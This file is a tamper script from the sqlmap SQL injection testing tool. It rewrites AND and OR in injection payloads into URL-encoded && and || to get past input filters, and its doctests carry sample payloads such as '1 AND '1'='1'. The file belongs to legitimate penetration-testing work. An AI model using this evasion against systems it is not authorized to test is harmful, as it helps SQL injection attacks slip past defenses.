#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import re

from lib.core.enums import PRIORITY

__priority__ = PRIORITY.HIGHEST

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    Replaces AND and OR logical operators with their symbolic counterparts (&& and ||)

    >>> tamper("1 AND '1'='1")
    "1 %26%26 '1'='1"
    >>> tamper('1 AND 2 BETWEEN 1 AND 3 AND 4')
    '1 %26%26 2 BETWEEN 1 AND 3 %26%26 4'
    """

    retVal = payload

    if payload:
        retVal = re.sub(r"(?i)(\bBETWEEN\b(?:(?!\bAND\b).)*\bAND\b)|\bAND\b", lambda match: match.group(1) or "%26%26", re.sub(r"(?i)\bOR\b", "%7C%7C", payload))  # Note: AND of the 'BETWEEN x AND y' is not a logical operator

    return retVal
